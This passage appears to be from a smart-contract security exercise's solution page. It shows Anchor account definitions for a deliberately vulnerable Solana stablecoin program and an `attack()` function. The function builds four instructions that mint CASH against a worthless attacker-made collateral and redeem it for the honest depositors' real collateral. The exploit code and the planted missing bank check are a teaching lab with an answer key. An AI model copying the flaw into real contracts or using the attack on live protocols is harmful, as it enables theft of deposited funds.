    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct CreateBank<'info> {
    #[account(
        init,
        payer = admin,
        space = 8 + Bank::INIT_SPACE,
        seeds = [b"bank", admin.key().as_ref()],
        bump
    )]
    pub bank: Account<'info, Bank>,
    pub cash_mint: Account<'info, Mint>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct AddCollateral<'info> {
    #[account(has_one = admin)]
    pub bank: Account<'info, Bank>,
    #[account(
        init,
        payer = admin,
        space = 8 + Collateral::INIT_SPACE,
        seeds = [b"collateral", bank.key().as_ref(), mint.key().as_ref()],
        bump
    )]
    pub collateral: Account<'info, Collateral>,
    pub mint: Account<'info, Mint>,
    #[account(token::mint = mint)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct PrintCash<'info> {
    pub bank: Account<'info, Bank>,
    #[account(has_one = bank, has_one = vault)]
    pub collateral: Account<'info, Collateral>,
    #[account(mut)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut, token::mint = collateral.mint, token::authority = depositor)]
    pub depositor_source: Account<'info, TokenAccount>,
    #[account(mut)]
    pub cash_mint: Account<'info, Mint>,
    #[account(mut, token::mint = cash_mint)]
    pub cash_destination: Account<'info, TokenAccount>,
    /// CHECK: the PDA that is the mint authority of CASH; it only signs the mint.
    #[account(seeds = [b"cash_auth"], bump)]
    pub cash_auth: UncheckedAccount<'info>,
    pub depositor: Signer<'info>,
    pub token_program: Program<'info, Token>,
}

#[derive(Accounts)]
pub struct Redeem<'info> {
    #[account(seeds = [b"bank"], bump)]
    pub bank: Account<'info, Bank>,
    #[account(has_one = bank, has_one = vault)]
    pub collateral: Account<'info, Collateral>,
    #[account(mut)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut, token::mint = collateral.mint)]
    pub redeemer_collateral: Account<'info, TokenAccount>,
    #[account(mut, address = bank.cash_mint)]
    pub cash_mint: Account<'info, Mint>,
    #[account(mut, token::mint = cash_mint, token::authority = redeemer)]
    pub redeemer_cash: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the official vault; it only signs the payout.
    #[account(seeds = [b"vault_auth"], bump)]
    pub vault_auth: UncheckedAccount<'info>,
    pub redeemer: Signer<'info>,
    pub token_program: Program<'info, Token>,
}

#[account]
#[derive(InitSpace)]
pub struct Bank {
    pub admin: Pubkey,
    /// The CASH mint this bank says it backs.
    pub cash_mint: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct Collateral {
    pub bank: Pubkey,
    pub mint: Pubkey,
    /// Receives the deposits of `mint`.
    pub vault: Pubkey,
}

#[error_code]
pub enum CashError {
    #[msg("the bank is not the official bank")]
    UntrustedBank,
}

/// What the attacker has to work with.
#[derive(Clone, Debug)]
pub struct Kit {
    /// Signs every step and pays the fees.
    pub attacker: Pubkey,
    /// The worthless mint the attacker created; `attacker_worthless` holds `FORGED_CASH` units of it.
    pub worthless_mint: Pubkey,
    pub attacker_worthless: Pubkey,
    /// A token account of `worthless_mint` that the attacker owns (empty).
    pub attacker_vault: Pubkey,
    /// The attacker's empty token accounts for CASH and for the real collateral.
    pub attacker_cash: Pubkey,
    pub attacker_collateral: Pubkey,
    /// The real CASH mint and its mint authority PDA.
    pub cash_mint: Pubkey,
    pub cash_auth: Pubkey,
    /// The official bank, its collateral, the vault that holds the honest deposits and the vault's authority PDA.
    pub official_bank: Pubkey,
    pub official_collateral: Pubkey,
    pub official_vault: Pubkey,
    pub vault_auth: Pubkey,
}

/// The four instructions of the attack, in order (see the statement).
pub fn attack(kit: &Kit) -> Vec<Instruction> {
    let bank = bank_address(&kit.attacker);
    let collateral = collateral_address(&bank, &kit.worthless_mint);
    let system_program = anchor_lang::system_program::ID;
    let token_program = anchor_spl::token::ID;
    let create_bank = Instruction {
        program_id: crate::ID,
        accounts: accounts::CreateBank {
            bank,
            cash_mint: kit.cash_mint,
            admin: kit.attacker,
            system_program,
        }
        .to_account_metas(None),
        data: instruction::CreateBank {}.data(),
    };
    let add_collateral = Instruction {
        program_id: crate::ID,
        accounts: accounts::AddCollateral {
            bank,
            collateral,
            mint: kit.worthless_mint,
            vault: kit.attacker_vault,
            admin: kit.attacker,
            system_program,
        }
        .to_account_metas(None),
        data: instruction::AddCollateral {}.data(),
    };
    let print_cash = Instruction {
        program_id: crate::ID,
        accounts: accounts::PrintCash {
            bank,
            collateral,
            vault: kit.attacker_vault,
            depositor_source: kit.attacker_worthless,
            cash_mint: kit.cash_mint,
            cash_destination: kit.attacker_cash,
            cash_auth: kit.cash_auth,
            depositor: kit.attacker,
            token_program,
        }
        .to_account_metas(None),
        data: instruction::PrintCash {
            amount: FORGED_CASH,
        }
        .data(),
    };
    let redeem = Instruction {
        program_id: crate::ID,
        accounts: accounts::Redeem {
            bank: kit.official_bank,
            collateral: kit.official_collateral,
            vault: kit.official_vault,
            redeemer_collateral: kit.attacker_collateral,
            cash_mint: kit.cash_mint,
            redeemer_cash: kit.attacker_cash,
            vault_auth: kit.vault_auth,
            redeemer: kit.attacker,
            token_program,
        }
        .to_account_metas(None),
        data: instruction::Redeem {
            amount: FORGED_CASH,
        }
        .data(),
    };
    vec![create_bank, add_collateral, print_cash, redeem]
}
```

Full tested solution: [`anchor/solutions/p1329_cashio_fake_collateral_replay/src/lib.rs`](../anchor/solutions/p1329_cashio_fake_collateral_replay/src/lib.rs)

</details>
